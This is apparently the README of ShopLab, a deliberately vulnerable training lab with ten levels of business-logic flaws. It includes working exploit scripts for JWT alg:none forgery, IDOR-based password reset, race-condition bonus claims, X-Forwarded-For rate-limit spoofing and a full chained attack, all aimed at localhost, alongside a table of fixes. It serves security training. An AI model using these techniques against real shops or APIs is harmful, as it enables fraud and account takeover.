# ShopLab — Business Logic Vulnerability Lab

> Multi-level CTF/pentest training platform simulating real bug bounty targets.
> 10 progressive levels. Vulnerabilities chain across levels.

---

## Quick Start

```bash
npm install
npm start
# → http://localhost:3000
```

**Default credentials:**

| Username | Password      | Role  |
|----------|---------------|-------|
| admin    | Admin@2024!   | admin |
| alice    | alice123      | user  |
| bob      | bob123        | user  |

---

## Lab Architecture

```
businessLogic/
├── server.js              Main Express server
├── db.js                  In-memory database + seed data
├── middleware/
│   ├── auth.js            JWT sign/verify (intentionally vulnerable)
│   └── rateLimiter.js     IP-based rate limiter (X-Forwarded-For trusted)
├── routes/
│   ├── auth.js            Register / Login / Profile
│   ├── level1.js          Price manipulation
│   ├── level2.js          Coupon abuse
│   ├── level3.js          Gift card logic flaws
│   ├── level4.js          Multi-step workflow bypass
│   ├── level5.js          Service mismatch (booking vs payment)
│   ├── level6.js          JWT misuse
│   ├── level7.js          Admin panel / privilege escalation
│   ├── level8.js          Race condition (TOCTOU)
│   ├── level9.js          Rate limit bypass + automation
│   └── level10.js         Full chained exploit
└── public/
    ├── index.html          Lab dashboard
    ├── login.html / register.html
    ├── level1.html … level10.html
    └── admin.html
```

---

## Level Guide

### Level 1 — Price Manipulation (Easy)
**Scenario:** E-commerce shop accepts product orders.
**Hint:** Where does the price come from in the order request?
**Technique:** Intercept the POST /api/level1/order request and modify the `price` field.
**Flag format:** `L1{...}`

### Level 2 — Coupon Abuse (Easy)
**Scenario:** Discount coupon system.
**Hints:**
- Apply the same coupon twice to the same cart
- Can you stack SAVE10 + SAVE20?
- Some coupons are for admins only — but is that enforced?

**Flag format:** `L2{...}` (multiple flags possible)

### Level 3 — Gift Card Logic Flaw (Medium)
**Scenario:** Gift card redemption and wallet transfer system.
**Hints:**
- What happens when you redeem with a negative `amount`?
- What happens when you transfer a negative amount to another user?
- Can you partially redeem a card and then redeem it again?

**Flag format:** `L3{...}`

### Level 4 — Multi-Step Workflow Bypass (Medium)
**Scenario:** Premium subscription with 3-step checkout.
**Steps:** Start → Payment → Confirm
**Hint:** Step 3 (/confirm) validates only that step 1 was completed. Try jumping from step 1 directly to step 3.
**Flag format:** `L4{...}`

### Level 5 — Service Mismatch (Medium)
**Scenario:** Travel booking platform — booking and payment are separate services.
**Hints:**
- What if you set `amount=0.01` when calling /pay?
- What happens if you upgrade your booking after payment?

**Flag format:** `L5{...}` (two distinct flags)

### Level 6 — JWT Misuse (Hard)
**Scenario:** JWT-gated premium features.
**Techniques:**

*Attack 1 — Algorithm None:*
```javascript
// In browser console:
header = btoa(JSON.stringify({alg:"none",typ:"JWT"})).replace(/=+$/,"")
payload = btoa(JSON.stringify({
  userId:"user-001", username:"alice", role:"admin",
  iat: Math.floor(Date.now()/1000)
})).replace(/=+$/,"")
forgedToken = header + "." + payload + "."
```

*Attack 2 — Weak Secret:*
```bash
# The JWT secret is: secret
# Generate a valid admin token:
node -e "
const jwt = require('jsonwebtoken');
console.log(jwt.sign({userId:'user-001',username:'alice',role:'admin'}, 'secret'));
"
```

**Flag format:** `L6{...}`

### Level 7 — Admin Panel / Privilege Escalation (Hard)
**Scenario:** User management panel with IDOR and weak admin controls.
**Techniques:**
1. **Horizontal IDOR:** GET /api/level7/user/{id} — change ID to another user's
2. **Account Takeover:** POST /api/level7/user/{id}/reset-password
3. **Vertical PrivEsc:** Use forged admin JWT from Level 6 to access /api/level7/admin/*

Known user IDs: `admin-001`, `user-001`, `user-002`

**Flag format:** `L7{...}` (multiple flags)

### Level 8 — Race Condition (Hard)
**Scenario:** One-time referral bonus ($50).
**Technique:** Send 15–20 parallel requests simultaneously:

```bash
# Bash parallel attack:
for i in $(seq 1 20); do
  curl -s -X POST http://localhost:3000/api/level8/claim-bonus \
    -H "Authorization: Bearer YOUR_TOKEN" &
done
wait

# Check result:
curl http://localhost:3000/api/level8/status \
  -H "Authorization: Bearer YOUR_TOKEN"
```

```python
# Python threading attack:
import threading, requests
TOKEN = "YOUR_JWT"
def claim():
    r = requests.post(
        "http://localhost:3000/api/level8/claim-bonus",
        headers={"Authorization": f"Bearer {TOKEN}"}
    )
    print(r.json())
threads = [threading.Thread(target=claim) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]
```

**Flag format:** `L8{...}`

### Level 9 — Rate Limit Bypass (Hard)
**Scenario:** Flash sale vouchers — 1 per IP per hour.
**Technique:** The rate limiter trusts `X-Forwarded-For`. Spoof it:

```bash
# Single bypass:
curl -X POST http://localhost:3000/api/level9/claim-voucher \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "X-Forwarded-For: 192.168.1.99"

# Bulk automation:
for i in $(seq 1 50); do
  curl -s -X POST http://localhost:3000/api/level9/claim-voucher \
    -H "Authorization: Bearer YOUR_TOKEN" \
    -H "X-Forwarded-For: 10.0.0.$i"
done
```

**Flag format:** `L9{...}`

### Level 10 — Full Chain Exploit (Extreme)
**Scenario:** "The Vault" — collect 3 keys using chained vulnerabilities.

**Key Alpha** — requires admin JWT (Level 6)
**Key Beta** — requires wallet ≥ $500 (via Level 3/8/9 money generation)
**Key Gamma** — requires ordering prod-006 for < $1 (Level 1)

**Flag format:** `L10{...}`

---

## Methodology

### Phase 1: Reconnaissance

```
Mapping Attack Surface:
├── GET /api                     → Full API map (leaked)
├── GET /api/level*/products     → Catalog endpoints
├── GET /api/level6/info         → JWT structure leak
├── GET /api/level8/instructions → Internal code comments
└── GET /api/level9/instructions → Rate limit implementation details

Identifying Trust Boundaries:
├── Client → Server: price, coupon codes, JWT algorithm
├── Service → Service: booking price vs payment amount
├── User → User: user ID in URL paths
└── Token Claims: role in JWT payload (never DB-verified)

Roles & Permissions:
├── user  → basic access
├── admin → /api/level7/admin/* endpoints
└── JWT role claim is the ONLY check (no DB lookup)
```

### Phase 2: Analysis

```
Breaking Assumptions:
├── "Price is sent from UI" → must come from server DB
├── "One coupon per cart" → needs deduplication check
├── "Payment means paid price" → amount should be locked
├── "Workflow has steps" → all steps must be server-enforced
└── "JWT is signed" → algorithm header must be ignored

State Manipulation Targets:
├── checkout sessions (level4)
├── coupon.usedBy array (level2)
├── gift card redeemed flag (level3/8)
├── referralClaims set (level8)
└── JWT payload fields (level6)
```

### Phase 3: Testing Checklist

**Business Logic:**
- [ ] Does any numeric input accept negative values?
- [ ] Can the same action be repeated (coupon reuse, bonus claim)?
- [ ] Can workflow steps be skipped or reordered?
- [ ] Are prices validated server-side?
- [ ] Are service-to-service amounts verified?

**Authorization:**
- [ ] Can you access other users' data by changing an ID?
- [ ] Can you access admin endpoints as a regular user?
- [ ] Is role authorization done via JWT claim or DB lookup?

**JWT:**
- [ ] Does the server accept `alg:none`?
- [ ] Is the JWT secret weak/default?
- [ ] Can role or other claims be modified and accepted?

**Rate Limiting:**
- [ ] Is rate limiting IP-based?
- [ ] Does it trust `X-Forwarded-For`?
- [ ] Can the same action be repeated from different "IPs"?

**Race Conditions:**
- [ ] Are any one-time actions (bonus, redemption) protected by a lock or transaction?
- [ ] What happens with 20 concurrent identical requests?

---

## Attack Walkthroughs

### Walkthrough 1: Getting Free Products (Level 1)

```bash
# Step 1: Login
TOKEN=$(curl -s -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | jq -r '.token')

# Step 2: Check product catalog
curl http://localhost:3000/api/level1/products | jq .

# Step 3: Place order — manipulate price to $0.01
curl -X POST http://localhost:3000/api/level1/order \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"prod-003","quantity":1,"price":0.01}'

# Result: $499.99 Enterprise plan for $0.01
# Flag: L1{pr1c3_m4n1pul4t10n_m4st3r}
```

### Walkthrough 2: Account Takeover Chain (Level 6 → 7)

```bash
# Step 1: Login as alice
TOKEN=$(curl -s -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | jq -r '.token')

# Step 2: Forge admin JWT with alg:none (Node.js)
ADMIN_TOKEN=$(node -e "
  const p = Buffer.from(JSON.stringify({
    userId:'user-001', username:'alice', role:'admin',
    iat: Math.floor(Date.now()/1000)
  })).toString('base64url');
  const h = Buffer.from(JSON.stringify({alg:'none',typ:'JWT'})).toString('base64url');
  console.log(h + '.' + p + '.');
")

# Step 3: Access admin user list
curl http://localhost:3000/api/level7/admin/users \
  -H "Authorization: Bearer $ADMIN_TOKEN" | jq .

# Step 4: Reset admin password
curl -X POST http://localhost:3000/api/level7/user/admin-001/reset-password \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"new_password":"hacked123"}'

# Step 5: Login as admin with new password
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"hacked123"}'
```

### Walkthrough 3: Race Condition Double Bonus (Level 8)

```python
#!/usr/bin/env python3
import threading
import requests

BASE = "http://localhost:3000"

# Login
r = requests.post(f"{BASE}/api/auth/login",
    json={"username": "alice", "password": "alice123"})
token = r.json()["token"]
headers = {"Authorization": f"Bearer {token}"}

results = []
lock = threading.Lock()

def claim_bonus():
    r = requests.post(f"{BASE}/api/level8/claim-bonus", headers=headers)
    with lock:
        results.append(r.json())

# Fire 20 threads simultaneously
threads = [threading.Thread(target=claim_bonus) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]

# Check status
status = requests.get(f"{BASE}/api/level8/status", headers=headers).json()
print(f"Wallet: ${status['walletBalance']}")
print(f"Bonus claimed: {status['bonusClaimedCount']}x")
print(f"Flag: {status.get('flag')}")
```

---

## Full Chain Exploit (Level 10)

```python
#!/usr/bin/env python3
"""
Full exploit chain for Level 10 — The Vault
Requires: pip install requests
"""
import requests
import threading
import json
import base64

BASE = "http://localhost:3000"

def b64url(data):
    return base64.b64encode(json.dumps(data).encode()).decode().rstrip("=").replace("+","-").replace("/","_")

def forge_admin_jwt(user_id, username):
    """Forge a JWT with alg:none and role:admin"""
    header = b64url({"alg": "none", "typ": "JWT"})
    import time
    payload = b64url({"userId": user_id, "username": username, "role": "admin", "iat": int(time.time())})
    return f"{header}.{payload}."

# ── Step 1: Login as alice ────────────────────────────────────
r = requests.post(f"{BASE}/api/auth/login",
    json={"username": "alice", "password": "alice123"})
data = r.json()
token = data["token"]
user_id = data["user"]["id"]
headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
print(f"[1] Logged in as alice, wallet: ${data['user']['wallet']}")

# ── Step 2: Forge admin JWT ───────────────────────────────────
admin_token = forge_admin_jwt(user_id, "alice")
admin_headers = {"Authorization": f"Bearer {admin_token}", "Content-Type": "application/json"}
print(f"[2] Forged admin JWT: {admin_token[:60]}...")

# ── Step 3: Submit Key Alpha ──────────────────────────────────
r = requests.post(f"{BASE}/api/level10/key/alpha", headers=admin_headers)
print(f"[3] Key Alpha: {r.json().get('message')}")

# ── Step 4: Bypass rate limit — claim vouchers with spoofed IPs ──
for i in range(20):
    h = {**headers, "X-Forwarded-For": f"10.0.{i}.1"}
    requests.post(f"{BASE}/api/level9/claim-voucher", headers=h)
print(f"[4] Claimed vouchers via IP spoofing")

# ── Step 5: Race condition — claim referral bonus N times ─────
results = []
def claim():
    r = requests.post(f"{BASE}/api/level8/claim-bonus", headers=headers)
    results.append(r.status_code)
threads = [threading.Thread(target=claim) for _ in range(20)]
[t.start() for t in threads]; [t.join() for t in threads]
print(f"[5] Race condition: {results.count(200)} successful bonus claims")

# ── Step 6: Negative transfer to boost wallet ─────────────────
r = requests.post(f"{BASE}/api/level3/transfer", headers=headers,
    json={"to_username": "bob", "amount": -500})
print(f"[6] Negative transfer: {r.json()}")

# ── Step 7: Check wallet & submit Key Beta ────────────────────
profile = requests.get(f"{BASE}/api/auth/profile", headers=headers).json()
wallet = profile["user"]["wallet"]
print(f"[7] Current wallet: ${wallet}")
if wallet >= 500:
    r = requests.post(f"{BASE}/api/level10/key/beta", headers=headers)
    print(f"    Key Beta: {r.json().get('message')}")

# ── Step 8: Price manipulation — order Vault Token for $0.01 ──
r = requests.post(f"{BASE}/api/level10/key/gamma", headers=headers,
    json={"product_id": "prod-006", "price": 0.01})
print(f"[8] Key Gamma: {r.json().get('message')}")

# ── Step 9: Unlock the Vault ──────────────────────────────────
r = requests.post(f"{BASE}/api/level10/unlock", headers=headers)
result = r.json()
print(f"\n[9] VAULT RESULT:")
print(f"    {result.get('message')}")
print(f"    FLAG: {result.get('flag')}")
```

---

## Burp Suite Testing Ideas

### Intruder — Race Condition (Level 8)
1. Capture POST /api/level8/claim-bonus request
2. Intruder → Attack type: **Pitchfork** (same request, no payloads)
3. Set thread count: 20
4. "Send group in parallel" (Burp Suite Pro)
5. Observe multiple 200 responses

### Intruder — Coupon Stacking (Level 2)
1. Capture POST /api/level2/apply-coupon
2. Intruder → Payload: list of coupon codes
3. Run — apply multiple codes to the same cart_id
4. Watch discount accumulate

### Repeater — JWT Manipulation (Level 6)
1. Copy your JWT to jwt.io, decode it
2. Change `"role": "user"` to `"role": "admin"`
3. Test with: secret `secret` to re-sign HS256, or use `alg:none`
4. Use modified token in Repeater tab

### Scanner — IDOR Discovery (Level 7)
1. Capture GET /api/level7/user/user-001 in Proxy
2. Send to Intruder, fuzz the user ID segment
3. Known IDs: admin-001, user-001, user-002
4. Observe different data returned per ID

---

## Fixes (Secure Versions)

| Level | Vulnerability | Fix |
|-------|--------------|-----|
| 1 | Client-provided price | Always look up price by product_id server-side |
| 2 | Coupon stacking/reuse | Check `cart.appliedCoupons.includes(code)` before adding; enforce role on coupon |
| 3 | Negative amounts | `if (amount <= 0) return 400` in redeem + transfer |
| 4 | Workflow skip | Check all prior steps: `completedSteps.includes(2) && session.paymentVerified` |
| 5 | Payment mismatch | Charge `booking.lockedPrice` server-side; disallow post-payment upgrades |
| 6 | JWT alg:none | Use `jwt.verify(token, secret, {algorithms: ['HS256']})` — whitelist algorithms |
| 7 | IDOR | Compare `req.user.userId === req.params.id`; verify role from DB not JWT |
| 8 | Race condition | Use atomic operations: `Set.prototype.has()` + lock, or DB `findOneAndUpdate` |
| 9 | Rate limit bypass | Use server's real socket IP (`req.socket.remoteAddress`), never X-Forwarded-For |
| 10 | Full chain | Apply all fixes above |

---

## Lab Expansion Ideas

- Add SSRF via webhook URL in order notifications
- Add SQLi (if replacing in-memory DB with SQLite)
- Add XML/XXE processing for invoice generation
- Add insecure deserialization in session cookies
- Add mass assignment vulnerability in user profile update
- Add OAuth/SSO misconfiguration level
- Add GraphQL introspection and batching abuse level
- Add subdomain takeover simulation
- Add 2FA bypass (backup codes stored in JWT)
- Add API versioning bypass (/v1 vs /v2 logic differences)
